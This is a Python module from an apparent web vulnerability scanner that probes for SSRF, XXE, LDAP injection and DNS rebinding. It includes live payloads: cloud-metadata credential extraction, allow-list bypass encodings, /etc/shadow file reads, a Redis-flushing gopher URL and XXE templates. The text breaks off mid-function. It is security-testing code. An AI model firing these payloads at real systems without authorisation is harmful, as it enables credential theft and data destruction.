from __future__ import annotations
import time
import logging
import threading
import re
import requests
from dataclasses import dataclass, field
from typing import Dict, List, Optional, Set, Tuple
from urllib.parse import urlencode, urlparse, parse_qsl, urlunparse, urljoin, quote

from .base import BaseScanner, response_seconds
from websecure.core.utils.net import is_static_asset


def _live_endpoints(endpoints: List[str], fallback: str) -> List[str]:
    """SSRF/XXE hedeflerinden statik varlıkları (.js/.css/_next/static …) ele.

    Keşif, paketleyici çıktısı statik dosyaları da endpoint listesine koyuyordu;
    bunlar XML/SSRF kabul etmez, param ne olursa olsun aynı baytı döndürür →
    her birine XML POST'u salmak boşa istek + sahte XXE riski (circlecoffee
    2026-12-13: tek .js chunk'ına 353 XML POST'u). Hepsi elenirse kök URL'e düş.
    """
    live = [u for u in endpoints if isinstance(u, str) and u and not is_static_asset(u)]
    return live or ([fallback] if not is_static_asset(fallback) else [])
from .lfi import FILE_CONTENT_RX, param_reads_files
from websecure.core.payloads import load_external_payloads, substitute_oob

from websecure.core.utils import random_string

logger = logging.getLogger(__name__)

# =============================================================================
# Configuration dataclasses
# =============================================================================

@dataclass
class OASTConfig:
    enabled: bool = True
    provider: str = "generic"
    dns_domain: Optional[str] = None
    token_prefix: str = "ws"
    timeout: int = 15
    enable_local_schemes: bool = True
    enable_metadata_probes: bool = True
    timing_threshold: float = 2.0


@dataclass
class SSRFXXEConfig:
    oast: OASTConfig = field(default_factory=OASTConfig)


# =============================================================================
# Constants
# =============================================================================

COMMON_URL_PARAMS = [
    "url", "redirect", "next", "dest", "destination", "callback", "u",
    "return", "return_to", "continue", "target", "endpoint", "webhook",
    "feed", "link", "out", "source", "file", "path", "image", "img",
    "avatar", "download", "proxy", "fetch", "load", "open", "read",
]

BODY_URL_KEYS = [
    "url", "webhook", "avatar", "image", "callback", "target",
    "endpoint", "feed", "source", "file", "path", "proxy",
]

# Cloud metadata endpoints
METADATA_BASES = [
    "http://169.254.169.254",   # AWS/GCP/Azure
    "http://100.100.100.200",   # Alibaba Cloud
    "http://192.168.0.1",       # Common router
    "http://10.0.0.1",          # Internal gateway
]
AWS_PATHS = [
    "/latest/meta-data/",
    "/latest/meta-data/iam/security-credentials/",
    "/latest/meta-data/hostname",
    "/latest/meta-data/public-keys/",
    "/latest/user-data",
    "/latest/dynamic/instance-identity/document",
]
GCP_PATHS = [
    "/computeMetadata/v1/instance/service-accounts/default/token",
    "/computeMetadata/v1/project/project-id",
    "/computeMetadata/v1/instance/hostname",
]
AZURE_PATHS = [
    "/metadata/instance?api-version=2021-02-01",
    "/metadata/identity/oauth2/token?api-version=2021-02-01&resource=https://management.azure.com/",
]
GCP_HEADERS = {"Metadata-Flavor": "Google"}
AZURE_HEADERS = {"Metadata": "true"}

# Cloud metadata success markers
METADATA_MARKERS = [
    "ami-id", "instance-id", "local-ipv4", "public-hostname",
    "service-accounts", "project-id",
    "IAMCredentials",
]

_SCAN_PORTS = [21, 22, 80, 443, 2375, 3306, 5432, 5672, 6379, 8080, 8443, 8888, 9200, 27017]

# ---------------------------------------------------------------------------
# Enhanced IP obfuscation table (merged from ssrf.py _IP_OBFUSCATIONS)
# Covers bypass of naive SSRF allow-lists/deny-lists
# ---------------------------------------------------------------------------
_IP_OBFUSCATIONS: Dict[str, List[str]] = {
    "localhost": [
        "127.0.0.1", "2130706433",      # decimal
        "0x7f000001",                    # hex single
        "0177.0.0.1",                   # octal
        "127.0.0.0x01",                # mixed
        "[::]",                         # IPv6 any
        "[::1]",                        # IPv6 loopback
        "localhost.",                   # trailing dot
        "LOCALHOST",                    # uppercase
        "0:0:0:0:0:ffff:7f00:0001",    # IPv6 mapped
        "localtest.me",                # public DNS -> 127.0.0.1
    ],
    "169.254.169.254": [
        "2852039166",                   # decimal
        "0xa9fea9fe",                   # hex
        "0251.0376.0251.0376",         # octal
        "169.254.169.254.",            # trailing dot
        "[::ffff:a9fe:a9fe]",          # IPv6 mapped
        "169.254.169.254%2F",          # URL encoded slash
    ],
}

# ---------------------------------------------------------------------------
# Internal service fingerprinting signatures (from ssrf.py SSRFLateralMovementProber)
# ---------------------------------------------------------------------------
_SERVICE_SIGNATURES: Dict[str, re.Pattern] = {
    "Redis":          re.compile(r"PONG|redis_version|\+OK", re.I),
    "Elasticsearch":  re.compile(r"cluster_name|tagline|version.*number", re.I),
    "Docker API":     re.compile(r"ApiVersion|OSType|ServerVersion", re.I),
    "MongoDB":        re.compile(r"ismaster|maxBsonObjectSize|ok.*1", re.I),
    "Kubernetes API": re.compile(r"kind.*Status|apiVersion|Unauthorized", re.I),
    "Consul":         re.compile(r"Config|Datacenter|NodeName", re.I),
    "Prometheus":     re.compile(r"go_gc_duration|# TYPE|# HELP", re.I),
    "Grafana":        re.compile(r"Grafana|grafana_info|dashboards", re.I),
}

# Known internal service endpoints for fingerprinting
_INTERNAL_SERVICE_TARGETS = [
    "http://127.0.0.1:9200/_cat/indices",               # Elasticsearch
    "http://127.0.0.1:2375/v1.24/containers/json",      # Docker API
    "http://127.0.0.1:8500/v1/agent/self",              # Consul
    "http://127.0.0.1:9090/metrics",                    # Prometheus
    "http://127.0.0.1:3000/api/health",                 # Grafana
    "http://172.17.0.1:2375/v1.24/containers/json",     # Docker bridge
]

# ---------------------------------------------------------------------------
# URL scheme payloads — extended with ftp/ldap/sftp from ssrf.py
# ---------------------------------------------------------------------------
_SCHEME_PAYLOADS_CORE = [
    "file:///etc/passwd",
    "file:///etc/shadow",
    "file:///proc/self/environ",
    "file:///windows/win.ini",
    "file:///c:/windows/win.ini",
    "dict://127.0.0.1:6379/info",
    "dict://127.0.0.1:11211/stats",
    "gopher://127.0.0.1:6379/_%2A1%0D%0A%248%0D%0Aflushall%0D%0A",
    # Extended protocols (from ssrf.py SSRFProtocolExpander)
    "ftp://127.0.0.1:21/",
    "ldap://127.0.0.1:389/",
    "sftp://127.0.0.1:22/",
]

# Protocol-specific response detection patterns
_PROTOCOL_DETECT: Dict[str, re.Pattern] = {
    "ftp://":    re.compile(r"220|230|ftp", re.I),
    "ldap://":   re.compile(r"objectClass|dc=", re.I),
    "sftp://":   re.compile(r"ssh-|protocol|banner", re.I),
    "dict://":   re.compile(r"redis_version|OS:", re.I),
    "gopher://": re.compile(r"\+OK|PONG", re.I),
}

def _load_ssrf_payloads() -> list:
    seen = set(_SCHEME_PAYLOADS_CORE)
    ext = []
    # keep_oob_token: {{OOB}} token'ı KORU → gönderim anında canlı OAST domain'iyle
    # değiştirilir (aşağıdaki döngülerde substitute_oob). Import-time çözüm domain'i
    # henüz bilmediğinden token'ı dondurup send-time'da çözmek gerekir.
    for line in load_external_payloads("ssrf", keep_oob_token=True):
        if line and line not in seen:
            seen.add(line)
            ext.append(line)
    return _SCHEME_PAYLOADS_CORE + ext

_SCHEME_PAYLOADS = _load_ssrf_payloads()

# OOB fallback host (used if no OAST domain configured)
_OOB_HOST = "ssrf-xxe-wsp.invalid"

# XXE templates
XXE_POC = """<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE x [ <!ENTITY ext SYSTEM "{U}"> ]>
<root><v>&ext;</v></root>"""

XXE_SVG = """<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "{U}"> ]>
<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100">
  <text>&xxe;</text>
</svg>"""

# XML endpoint auto-discovery paths (from xxe.py)
_XML_PATHS = [
    "/api/import", "/api/upload", "/api/xml", "/api/soap",
    "/soap", "/wsdl", "/services", "/api/data",
    "/import", "/upload", "/api/v1/import", "/api/v1/xml",
]

# XXE file targets — core + xxe.txt wordlist
_XXE_TARGETS_CORE = [
    "file:///etc/passwd",
    "file:///etc/hostname",
    "file:///proc/self/environ",
    "file:///windows/win.ini",
]

# Extended file list for all XXE sub-techniques
# Dosya İÇERİĞİ imzaları (yalnız gerçekten okunmuş dosyada görünür). O7b tur-2:
# eski "error.*file|no such file|Administrator|bin/bash" desenleri her Node/Java
# stack trace'inde (dosya yolları) eşleşiyordu → juice'ın 500 "Unexpected path"
# sayfası "XXE File Leak (Critical)" oldu.
_FILE_LEAK_RX = re.compile(
    r"root:[^:\n]*:0:0:|\[fonts\]|for 16-bit app support|\[boot loader\]",
    re.I,
)


def _xxe_leaks_file(body: str, baseline: str) -> bool:
    """Yanıt dosya içeriği imzası taşıyor ve aynı imza payload'sız yanıtta YOK mu?"""
    return bool(_FILE_LEAK_RX.search(body or "")) and not _FILE_LEAK_RX.search(baseline or "")


def _xxe_baseline(session, url: str) -> str:
    """Payload'sız (DTD'siz) XML yanıtı — sayfa zaten imzayı içeriyorsa FP olmasın."""
    resp = _post_xml_payload(session, url, '<?xml version="1.0"?><root><id>wstest</id></root>', timeout=8)
    return (getattr(resp, "text", "") or "")[:3000] if resp is not None else ""


_XXE_TARGET_FILES = [
    "/etc/passwd", "/etc/shadow", "/etc/hosts",
    "/proc/self/environ", "/proc/self/cmdline",
    "/windows/win.ini", "/windows/system32/drivers/etc/hosts",
    "C:\\Windows\\win.ini", "C:\\boot.ini",
]

def _load_xxe_targets() -> list:
    seen = set(_XXE_TARGETS_CORE)
    ext = []
    for line in load_external_payloads("xxe", keep_oob_token=True):
        for m in re.finditer(r'(?:SYSTEM\s+"([^"]+)"|href="([^"]+)")', line):
            uri = m.group(1) or m.group(2)
            if uri and uri not in seen:
                seen.add(uri)
                ext.append(uri)
    return _XXE_TARGETS_CORE + ext

_XXE_TARGETS = _load_xxe_targets()

# XXE success markers
_XXE_MARKERS = [
    r"root:x:0:0",
    r"\[fonts\]",
    r"HOME=/",
    r"PATH=/",
]

# Error fingerprints indicating SSRF connectivity


# =============================================================================
# Helper functions
# =============================================================================

def _encode_ip_variants(ip: str) -> List[str]:
    """
    Generate IP encoding variants to bypass SSRF allow-lists.
    Uses the enhanced _IP_OBFUSCATIONS table for known IPs,
    falls back to standard numeric encoding for others.
    """
    # Use the richer table for known IPs
    for canonical, variants in _IP_OBFUSCATIONS.items():
        if ip == canonical or ip in variants:
            return list(variants)
    # Fallback: generate numeric variants
    try:
        a, b, c, d = (int(x) for x in ip.split("."))
        return [
            ip,
            ".".join(f"{p:03o}" for p in (a, b, c, d)),                       # Octal
            ".".join(f"{p:02x}" for p in (a, b, c, d)),                       # Hex dotted
            str(a * (256 ** 3) + b * (256 ** 2) + c * 256 + d),              # Decimal
            "0x" + "".join(f"{p:02x}" for p in (a, b, c, d)),                # Hex single
        ]
    except ValueError:
        return [ip]


def _inject_url_param(url: str, param: str, value: str) -> str:
    parsed = urlparse(url)
    qs = dict(parse_qsl(parsed.query))
    qs[param] = value
    return urlunparse(parsed._replace(query=urlencode(qs)))


def _has_metadata_marker(text: str) -> bool:
    lower = text.lower()
    return any(m.lower() in lower for m in METADATA_MARKERS)


def _detect_xxe_in_response(text: str) -> Optional[str]:
    """Returns matched marker if XXE file contents appear in the response."""
    for marker in _XXE_MARKERS:
        if re.search(marker, text):
            return marker
    return None


_XML_EP_CACHE: Dict[Tuple[int, str], List[str]] = {}
_XML_EP_LOCK = threading.Lock()


def _path_key(url: str) -> str:
    """Aynı XML ucunu sorgu dizesinden bağımsız tanımak için scheme+host+path."""
    p = urlparse(url)
    return f"{p.scheme}://{p.netloc}{p.path or '/'}"


def _detect_xml_endpoints(base_url: str, session) -> List[str]:
    """
    Scan common XML-accepting paths and return reachable ones.
    Falls back to base_url if none are found. (Ported from xxe.py)

    _XML_PATHS ORİJİNE bağlıdır (uç noktaya değil) → keşif oturum+orijin başına
    BİR KEZ yapılır. Eskiden her uç nokta için (×3 prober) aynı 12 GET tekrar
    atılıyordu; Juice Shop'ta ssrf_xxe fazı bu yüzden süre tavanına takılıyordu.
    """
    parsed = urlparse(base_url)
    base = f"{parsed.scheme}://{parsed.netloc}"
    key = (id(session), base)
    with _XML_EP_LOCK:
        cached = _XML_EP_CACHE.get(key)
    if cached is None:
        cached = _probe_xml_paths(base, session)
        with _XML_EP_LOCK:
            _XML_EP_CACHE[key] = cached
    return list(cached) or [base_url]


# Bounded proximity: the words must belong to ONE parser error message. The old
# unbounded ``XML.*parse.*error`` matched anywhere inside a single-line minified
# HTML page (``xmlns`` … ``JSON.parse`` … ``error``) → 6 sahte High XXE on a Next.js
# site's /soap /wsdl /services (circlecoffee 2026-12-11). "DOCTYPE not allowed" /
# "entity not permitted" were dropped: those messages mean XXE is BLOCKED.
_XML_PARSE_ERROR_RE = re.compile(r"(?i)\bxml.{0,40}?pars(?:e|ing|er).{0,40}?error")


def _xml_parser_error_signal(session, url: str, resp, text: str) -> bool:
    """The XML parser choked on OUR DTD payload — not a block page, not page chrome.

    * blocked/absent/throttled answers (401/403/404/405/429) are not parser output;
    * the error must be absent from a DTD-less benign XML POST to the same URL —
      if plain XML also yields it, the endpoint just doesn't take XML at all.
    """
    try:
        if int(getattr(resp, "status_code", 0) or 0) in (0, 401, 403, 404, 405, 429):
            return False
    except (TypeError, ValueError):
        return False
    if not _XML_PARSE_ERROR_RE.search(text or ""):
        return False
    return not _XML_PARSE_ERROR_RE.search(_xxe_baseline(session, url) or "")


def _xml_targets_for(endpoints: List[str], session, per_origin: int) -> List[str]:
    """Uç listesinden TEKİL XML hedefleri (yol bazında; sıra korunur).

    Her uç için _detect_xml_endpoints(ep)[:per_origin] alınır; aynı yol bir kez
    döner → orijinde bulunan XML uçları N uç nokta için N kez saldırıya uğramaz.
    """
    seen: Set[str] = set()
    out: List[str] = []
    for ep in endpoints:
        for xep in _detect_xml_endpoints(ep, session)[:per_origin]:
            k = _path_key(xep)
            if k not in seen:
                seen.add(k)
                out.append(xep)
    return out


def _probe_xml_paths(base: str, session) -> List[str]:
    """Orijindeki bilinen XML yollarından gerçekten var olanları döndürür."""
    found: List[str] = []
    # soft-404/catch-all farkındalı varlık kontrolü (modül fonksiyonu olduğundan
    # BaseScanner.path_exists yerine paylaşılan baseline doğrudan kullanılır).
    try:
        from websecure.core.fp_reducer import SoftNotFoundBaseline as _SNFB
        _bl = _SNFB.for_target(session, base)
    except Exception as _swallowed:
        logger.debug("%s yutuldu: %r", "scanners.ssrf_xxe._probe_xml_paths", _swallowed)
        _bl = None
    for path in _XML_PATHS:
        url = urljoin(base + "/", path.lstrip("/"))
        try:
            r = session.get(url, timeout=5, verify=False)
            _ok = (_bl.is_genuine_hit(r) if _bl is not None
                   else r.status_code not in (404, 410))
            if _ok:
                found.append(url)
        except Exception as _fix_e:
            logger.debug(f"[scanners.ssrf_xxe] {type(_fix_e).__name__}: {_fix_e!r}")
    return found


def _post_xml_payload(session, url: str, xml: str, timeout: int = 10) -> Optional[requests.Response]:
    """POST XML payload with appropriate content-type. (Ported from xxe.py)"""
    for ct in ["application/xml", "text/xml"]:
        try:
            r = session.post(
                url, data=xml.encode("utf-8"),
                headers={"Content-Type": ct}, timeout=timeout, verify=False,
            )
            return r
        except Exception as _fix_e:
            logger.debug(f"[scanners.ssrf_xxe] {type(_fix_e).__name__}: {_fix_e!r}")
    return None


def _identify_service(body: str) -> Optional[str]:
    """Match response body against known internal service signatures."""
    for service, pattern in _SERVICE_SIGNATURES.items():
        if pattern.search(body):
            return service
    return None


# =============================================================================
# SSRFScanner
# =============================================================================

class SSRFScanner(BaseScanner):
    """
    Server-Side Request Forgery (SSRF) Scanner.

    Out-of-band doğrulama ``_test_oast_dns`` (OASTClient/poller) ile yapılır.

    Techniques:
    - Cloud metadata endpoint probing (AWS, GCP, Azure, Alibaba)
    - Enhanced IP encoding variants (10+ localhost bypass variants)
    - AWS IAM credential chain extraction (role -> secret keys)
    - URL scheme abuse: file://, gopher://, dict://, ftp://, ldap://, sftp://
    - Protocol-specific response fingerprinting
    - Internal port scanning via response timing
    - Internal service fingerprinting (Redis, Elasticsearch, Docker, MongoDB, etc.)
    - Body-based SSRF (POST parameters containing URL fields)
    - OAST DNS callback (when dns_domain is configured)
    """

    name = "ssrf"
    phase = "offensive"

    def __init__(self, session=None, results: Dict = None, debug=False,
                 config: Optional[SSRFXXEConfig] = None):
        super().__init__(session, results, debug)
        self.config = config or SSRFXXEConfig()

    def run(self, url: str, **kwargs) -> Dict:
        bucket = self.name
        self.results.setdefault(bucket, [])

        endpoints = _live_endpoints(kwargs.get("endpoints") or [url], url)
        logger.info(f"[SSRF] Scanning {len(endpoints)} endpoints")

        for ep in endpoints:
            self._scan_endpoint(ep, bucket)
            self._scan_ldap_injection(ep, bucket)
            self._scan_dns_rebinding(ep, bucket)

        return self.results

    # -------------------------------------------------------------------------
    # LDAP Injection
    # -------------------------------------------------------------------------

    def _scan_ldap_injection(self, url: str, bucket: str) -> None:
        """LDAP injection — auth bypass ve blind veri sızdırma tespiti."""
        from urllib.parse import parse_qsl, urlparse
        parsed = urlparse(url)
        params = [p for p, _ in parse_qsl(parsed.query)]
        if not params:
            return

        ldap_bypass = [
            "*",
            "*)(&",
            "*)(uid=*))(|(uid=*",
            "admin)(&(password=*))",
            ")(|(password=*)",
            "*))(|(objectClass=*",
            "' or (cn=*)(",
            "*)(|(objectClass=organizationalPerson)",
        ]
        ldap_error_sigs = [
            r"LDAPException", r"javax\.naming", r"com\.sun\.jndi",
            r"ldap_.*error", r"LDAP.*syntax.*error", r"Invalid DN",
            r"No Such Object", r"ldap_search", r"Directory.*error",
            r"objectClass.*violation", r"naming.*exception",
        ]

        for param in params:
            baseline = self.fetch_baseline(url)
            if not baseline:
                continue

            for payload in ldap_bypass:
                injected = self.inject_param(url, param, payload)
                try:
                    resp = self.session.get(injected, timeout=8)
                except Exception as _swallowed:
                    logger.debug("%s yutuldu: %r", "scanners.ssrf_xxe._scan_ldap_injection", _swallowed)
                    continue
                text = resp.text or ""
                for sig in ldap_error_sigs:
                    if re.search(sig, text, re.IGNORECASE):
                        self.add(bucket, {
                            "type": "LDAP Injection",
                            "severity": "High",
                            "url": url,
                            "parameter": param,
                            "payload": payload,
                            "evidence": f"LDAP error signature matched: {sig}",
                            "detection_method": "error_based",
                        })
                        return
                # Auth bypass heuristic: response grew significantly with wildcard
                if (payload == "*" and resp.status_code == 200
                        and baseline.status_code != 200):
                    self.add(bucket, {
                        "type": "LDAP Injection (Auth Bypass)",
                        "severity": "Critical",
                        "url": url,
                        "parameter": param,
                        "payload": payload,
                        "evidence": f"Status {baseline.status_code}→{resp.status_code} with wildcard payload",
                        "detection_method": "boolean_blind",
                    })
                    return

    # -------------------------------------------------------------------------
    # DNS Rebinding
    # -------------------------------------------------------------------------

    def _scan_dns_rebinding(self, url: str, bucket: str) -> None:
        """
        DNS rebinding — SSRF'in iç-ağ varyantı.
        İki teknik kontrol eder:
        1. TTL=0 rebinding payload'ı: özel domain server → önce dış IP, sonra 127.0.0.1
        2. Loopback varyantları (0.0.0.0, [::]): bazı resolver'lar bunları çözer
        """
        from urllib.parse import parse_qsl, urlparse
        parsed = urlparse(url)
        params = [p for p, _ in parse_qsl(parsed.query) if p.lower() in COMMON_URL_PARAMS]
        if not params:
            return

        # Known DNS rebinding / loopback bypass payloads
        rebind_payloads = [
            "http://0.0.0.0/",
            "http://[::]/",
            "http://[::1]/",
            "http://0/",
            "http://0177.0.0.1/",           # Octal 127
            "http://2130706433/",            # Decimal 127.0.0.1
            "http://0x7f000001/",            # Hex 127.0.0.1
            "http://127.1/",
            "http://127.0.1/",
        ]

        internal_markers = [
            r"ssh-\d+\.\d+", r"220.*FTP", r"HTTP/1\.[01]",
            r"<title>.*Admin", r"redis_version",
        ]

        for param in params:
            # Kapalı-hedef kontrolü: app param'ı yok sayıyorsa tüm loopback payload'ları
            # bununla aynı 200'ü döndürür → diferansiyel yok → sahte flag yok.
            ctrl_status, ctrl_len, ctrl_text = self._ssrf_control(url, param)
            for payload in rebind_payloads:
                injected = self.inject_param(url, param, payload)
                try:
                    resp = self.session.get(injected, timeout=5, allow_redirects=False)
                except Exception as _swallowed:
                    logger.debug("%s yutuldu: %r", "scanners.ssrf_xxe._scan_dns_rebinding", _swallowed)
                    continue
                text = resp.text or ""
                if resp.status_code in (200, 301, 302, 307):
                    for sig in internal_markers:
                        if re.search(sig, text, re.IGNORECASE):
                            self.add(bucket, {
                                "type": "DNS Rebinding / SSRF Loopback Bypass",
                                "severity": "High",
                                "url": url,
                                "parameter": param,
                                "payload": payload,
                                "evidence": f"Internal marker '{sig}' in response",
                                "detection_method": "response_content",
                            })
                            break
                    else:
                        # Heuristik: loopback payload'ında BEKLENMEDİK + kontrolden FARKLI
                        # 200. Düz 200 (param yok sayılmış) tek başına KANIT DEĞİL.
                        if (resp.status_code == 200 and len(text) > 100
                                and self._differs_from_control(
                                    resp.status_code, text, ctrl_status, ctrl_len, ctrl_text)):
                            self.add(bucket, {
                                "type": "DNS Rebinding / SSRF Loopback Bypass",
                                "severity": "Medium",
                                "url": url,
                                "parameter": param,
                                "payload": payload,
                                "evidence": f"HTTP 200 differs from closed-target control "
                                            f"({len(text)} bytes vs ctrl {ctrl_len})",
                                "detection_method": "control_differential",
                            })
                            break

    def _scan_endpoint(self, url: str, bucket: str):
        parsed = urlparse(url)
        qs = parse_qsl(parsed.query)
        url_params = [p for p, _ in qs if p.lower() in COMMON_URL_PARAMS]

        for param in url_params:
            self._test_cloud_metadata(url, param, qs, bucket)
            self._test_scheme_abuse(url, param, bucket)
            if self.config.oast.enable_metadata_probes:
                self._test_internal_ports(url, param, bucket)

        # Service fingerprinting via SSRF injection
        self._test_service_fingerprint(url, url_params[:2] if url_params else [], bucket)

        # Body-based SSRF
        self._test_body_ssrf(url, bucket)

        # OAST DNS callback
        if self.config.oast.dns_domain:
            self._test_oast_dns(url, url_params, bucket)

    # -------------------------------------------------------------------------
    # Cloud metadata probing with AWS credential chain extraction
    # -------------------------------------------------------------------------

    def _test_cloud_metadata(self, url: str, param: str, qs: List[Tuple], bucket: str):
        metadata_targets = []
        for base_ip in ["169.254.169.254", "100.100.100.200"]:
            for variant in _encode_ip_variants(base_ip):
                for path in AWS_PATHS:
                    metadata_targets.append((f"http://{variant}{path}", {}, "AWS"))
                for path in GCP_PATHS:
                    metadata_targets.append((f"http://{variant}{path}", GCP_HEADERS, "GCP"))
                for path in AZURE_PATHS:
                    metadata_targets.append((f"http://{variant}{path}", AZURE_HEADERS, "Azure"))

        for meta_url, extra_headers, cloud in metadata_targets:
            t_url = _inject_url_param(url, param, meta_url)
            try:
                # allow_redirects=False ZORUNLU: aksi halde hedef bir açık-yönlendirme
                # ise (örn. /redirect?url=...) scanner 302'yi takip edip GERÇEK
                # 169.254.169.254'e SCANNER makinesinden istek atar → ağ koşuluna
                # göre flaky FP + yanlış metodoloji (scanner'ın ağ konumu hedefinki
                # değil). SSRF, HEDEFİN yanıtına yansıyan marker ile tespit edilir.
                resp = self.session.get(t_url, headers=extra_headers, timeout=4,
                                        allow_redirects=False)
                # Marker, HEDEFİN getirdiği metadata YANITINDA olmalı — bizim ENJEKTE
                # ettiğimiz payload URL'inin echo'sunda DEĞİL. Aksi halde payload yolu
                # ('.../instance-identity/...') "instance-id" marker'ına substring
                # olarak takılıp REFLECTION'ı metadata sanıyordu (sahte Critical).
                # Payload'ı (ham + urlencode'lu) yanıttan çıkarıp öyle kontrol et.
                _clean = (resp.text or "").replace(meta_url, "").replace(quote(meta_url, safe=""), "")
                if resp.status_code == 200 and _has_metadata_marker(_clean):
                    # AWS credential chain: if IAM credentials endpoint found, extract role name
                    credential_data = None
                    if cloud == "AWS" and "security-credentials" in meta_url:
                        role_match = re.search(r"([A-Za-z0-9_\-]+)", resp.text)
                        if role_match:
                            role_name = role_match.group(1)
                            cred_meta_url = meta_url.rstrip("/") + "/" + role_name
                            cred_t_url = _inject_url_param(url, param, cred_meta_url)
                            try:
                                cred_resp = self.session.get(cred_t_url, timeout=6)
                                cred_body = cred_resp.text[:1000]
                                if "AccessKeyId" in cred_body or "SecretAccessKey" in cred_body:
                                    credential_data = {
                                        "role": role_name,
                                        "cred_snippet": cred_body[:300],
                                    }
                            except Exception as _fix_e:
                                logger.debug(f"[scanners.ssrf_xxe] {type(_fix_e).__name__}: {_fix_e!r}")

                    finding = {
                        "type": "SSRF — Cloud Metadata Exposed",
                        "severity": "Critical",
                        "url": url,
                        "parameter": param,
                        "payload": meta_url,
                        "cloud_provider": cloud,
                        "evidence": resp.text[:300],
                    }
                    if credential_data:
                        finding["credentials_extracted"] = credential_data
                    self.add(bucket, finding)
                    logger.warning(f"[SSRF] Cloud metadata ({cloud}) via {url} param={param}")
                    return
            except (requests.exceptions.RequestException, ValueError) as exc:
                # ValueError: bkz. _test_scheme_abuse — bozuk redirect Location'ı
                # requests urlparse ederken çökebilir; tarama akışını korumak için yakala.
                logger.debug(f"[SSRF] Cloud metadata probe failed for {meta_url!r}: {exc!r}")

    # -------------------------------------------------------------------------
    # URL scheme abuse — extended with ftp/ldap/sftp/protocol fingerprinting
    # -------------------------------------------------------------------------

    def _test_scheme_abuse(self, url: str, param: str, bucket: str):
        if not self.config.oast.enable_local_schemes:
            return

        for payload in _SCHEME_PAYLOADS:
            # {{OOB}} token → canlı OAST domain (yoksa .invalid). Statik imza yok.
            payload = substitute_oob(payload, self.config.oast.dns_domain)
            t_url = _inject_url_param(url, param, payload)
            try:
                resp = self.session.get(t_url, timeout=6, allow_redirects=False)
                text = resp.text or ""

                # file:// markers — yalnız URL getirici file:// şemasını izlediyse SSRF.
                # Parametre düz dosya yolunu da okuyorsa bu bir LFI'dır (lfi fazının
                # bulgusu); burada SSRF diye ikinci kez raporlanmaz.
                if FILE_CONTENT_RX.search(text):
                    if param_reads_files(self.session, url, param):
                        return
                    self.add(bucket, {
                        "type": "SSRF — URL Scheme Abuse (LFI via file://)",
                        "severity": "Critical",
                        "url": url,
                        "parameter": param,
                        "payload": payload,
                        "evidence": text[:200],
                    })
                    return

                # Protocol-specific fingerprint detection
                scheme_prefix = (payload.split("://")[0] + "://") if "://" in payload else ""
                detect_re = _PROTOCOL_DETECT.get(scheme_prefix)
                if detect_re and resp.status_code == 200 and detect_re.search(text):
                    self.add(bucket, {
                        "type": f"SSRF — URL Scheme Abuse ({scheme_prefix})",
                        "severity": "High",
                        "url": url,
                        "parameter": param,
                        "payload": payload,
                        "evidence": text[:200],
                    })
                    return

                # Generic gopher/dict positive detection — yalnız İÇ-SERVİS BANNER'I
                # yanıta yansımışsa. dict://, gopher:// bilinen servislere (redis,
                # memcached…) konuşur; düz 200 (param yok sayılmış) KANIT DEĞİL.
                # Eski bare-200 şartı her güvenli app'te sahte 'Scheme Abuse' üretiyordu.
                if payload.startswith(("dict://", "gopher://")) and resp.status_code == 200:
                    svc = _identify_service(text)
                    if svc:
                        self.add(bucket, {
                            "type": f"SSRF — URL Scheme Abuse ({payload.split(':')[0]}://)",
                            "severity": "High",
                            "url": url,
                            "parameter": param,
                            "payload": payload,
                            "service": svc,
                            "evidence": f"Internal service '{svc}' reflected: {text[:200]}",
                        })
                        return
            except (requests.exceptions.RequestException, ValueError) as exc:
                # ValueError: requests, allow_redirects=False'ta bile resp._next için
                # Location'ı urlparse eder; hedef bozuk bir Location (örn. bracketed
                # IPv4 'http://[127.0.0.1]/') dönerse ValueError fırlar. Yakalamazsak
                # tüm endpoint taraması çöker (önceki bug).
                logger.debug(f"[SSRF] Scheme abuse probe failed for {payload!r}: {exc!r}")

    # -------------------------------------------------------------------------
    # Internal port scanning via timing
    # -------------------------------------------------------------------------

    def _ssrf_control(self, url: str, param: str,
                      control_value: str = "http://127.0.0.1:1/"):
        """SSRF param'ına KAPALI/erişilemez bir iç hedef enjekte ederek uygulamanın
        'param yok sayıldı / fetch başarısız' yanıtını öğrenir.

        Döner: (status, body_len, body) ya da hata olursa (None, 0, "").

        NEDEN: Hedef SSRF param'ını tamamen yok sayıyorsa (SPA/parked/güvenli app —
        baskın durum) HER port/şema denemesi bu kontrol yanıtının AYNISINI döndürür.
        Hedeften gelen düz 200, bir iç portun açık olduğunun KANITI DEĞİLDİR; yalnız
        bu kontrolden FARKLI bir yanıt (veya iç-servis banner'ı) gerçek sinyaldir.
        Eski hâl bare-200'ü kanıt sayıp her taramada ~28 sahte 'Internal Port Open'
        üretiyordu."""
        try:
            ctrl_url = _inject_url_param(url, param, control_value)
            r = self.session.get(ctrl_url, timeout=6, allow_redirects=False)
            t = r.text or ""
            return r.status_code, len(t), t
        except requests.exceptions.RequestException:
            return None, 0, ""

    @staticmethod
    def _differs_from_control(status: int, text: str,
                              ctrl_status, ctrl_len: int, ctrl_text: str) -> bool:
        """Yanıt, kapalı-hedef kontrolünden anlamlı şekilde farklı mı?
        Kontrol kurulamadıysa (None) muhafazakâr davran → fark yok say (flag'leme)."""
        if ctrl_status is None:
            return False
        if status != ctrl_status:
            return True
        # uzunluk gürültü payını aşan farkla değişti mi
        if abs(len(text) - ctrl_len) > max(64, int(ctrl_len * 0.2)):
            return True
        return False

    def _test_internal_ports(self, url: str, param: str, bucket: str):
        threshold = self.config.oast.timing_threshold
        try:
            t0 = time.time()
            self.session.get(url, timeout=5)
            baseline = time.time() - t0
        except requests.exceptions.RequestException:
            baseline = 1.0

        # Kapalı-port kontrolü: param yok sayılıyorsa tüm denemeler buna eşit çıkar
        # → diferansiyel yok → hiçbir şey flag'lenmez (sahte 'port açık' seli biter).
        ctrl_status, ctrl_len, ctrl_text = self._ssrf_control(url, param)

        for ip in ["127.0.0.1", "localhost"]:
            for port in _SCAN_PORTS:
                probe_url = f"http://{ip}:{port}/"
                t_url = _inject_url_param(url, param, probe_url)
                t0 = time.time()
                try:
                    resp = self.session.get(t_url, timeout=threshold + 2, allow_redirects=False)
                    elapsed = time.time() - t0
                    text = resp.text or ""
                    service = _identify_service(text)
                    differs = self._differs_from_control(
                        resp.status_code, text, ctrl_status, ctrl_len, ctrl_text)
                    if resp.status_code == 200 and service:
